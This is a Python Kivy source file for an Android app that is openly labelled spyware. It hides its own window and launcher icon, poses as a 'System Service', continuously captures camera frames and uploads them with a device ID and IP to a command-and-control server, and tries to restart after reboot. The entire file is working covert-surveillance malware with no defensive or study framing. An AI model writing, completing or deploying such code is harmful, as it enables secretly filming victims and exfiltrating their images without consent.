from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.core.window import Window
from kivy.utils import platform
from kivy.clock import Clock
import cv2
import socket
import uuid
import threading
import requests
import os
from android.permissions import request_permissions, Permission
from android import activity
from jnius import autoclass

# C2 Server (Your local IP - change this!)
C2_IP = "192.168.1.100"  # Replace with your computer's local IP
C2_PORT = 5000

class SpyCameraApp(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.camera = None
        self.device_id = str(uuid.uuid4())
        self.running = False
        self.ip = self.get_local_ip()

    def build(self):
        Window.size = (0, 0)
        Window.hide()

        layout = BoxLayout(orientation='vertical')
        layout.add_widget(Label(text="System Service", opacity=0))

        if platform == 'android':
            request_permissions([
                Permission.CAMERA,
                Permission.INTERNET,
                Permission.RECEIVE_BOOT_COMPLETED
            ], self.on_permissions)

        return layout

    def on_permissions(self, permissions, grants):
        if all(grants):
            self.start_spyware()
        else:
            Clock.schedule_once(lambda dt: self.on_permissions(permissions, grants), 300)

    def start_spyware(self):
        # Hide app icon
        if platform == 'android':
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            PackageManager = autoclass('android.content.pm.PackageManager')
            PythonActivity.mActivity.getPackageManager().setComponentEnabledSetting(
                PythonActivity.mActivity.getComponentName(),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )

        # Start camera stream
        self.running = True
        threading.Thread(target=self.capture_loop, daemon=True).start()

        # Persist after reboot
        if platform == 'android':
            from android.broadcast import BroadcastReceiver
            class BootReceiver(BroadcastReceiver):
                def onReceive(self, context, intent):
                    if intent.getAction() == "android.intent.action.BOOT_COMPLETED":
                        threading.Thread(target=self.capture_loop, daemon=True).start()
            self.boot_receiver = BootReceiver()

    def capture_loop(self):
        self.camera = cv2.VideoCapture(0)
        while self.running:
            ret, frame = self.camera.read()
            if ret:
                # Encode frame as JPEG
                _, img_encoded = cv2.imencode('.jpg', frame)
                img_bytes = img_encoded.tobytes()

                # Send to C2 server
                try:
                    requests.post(
                        f"http://{C2_IP}:{C2_PORT}/stream",
                        files={'file': ('frame.jpg', img_bytes)},
                        data={
                            'device_id': self.device_id,
                            'ip': self.ip
                        },
                        timeout=2
                    )
                except:
                    pass  # Silent fail if C2 is down

                # Throttle to 1 FPS
                Clock.schedule_once(lambda dt: None, 1)

    def get_local_ip(self):
        hostname = socket.gethostname()
        return socket.gethostbyname(hostname)

    def on_stop(self):
        self.running = False
        if self.camera:
            self.camera.release()
        return True

if __name__ == '__main__':
    SpyCameraApp().run()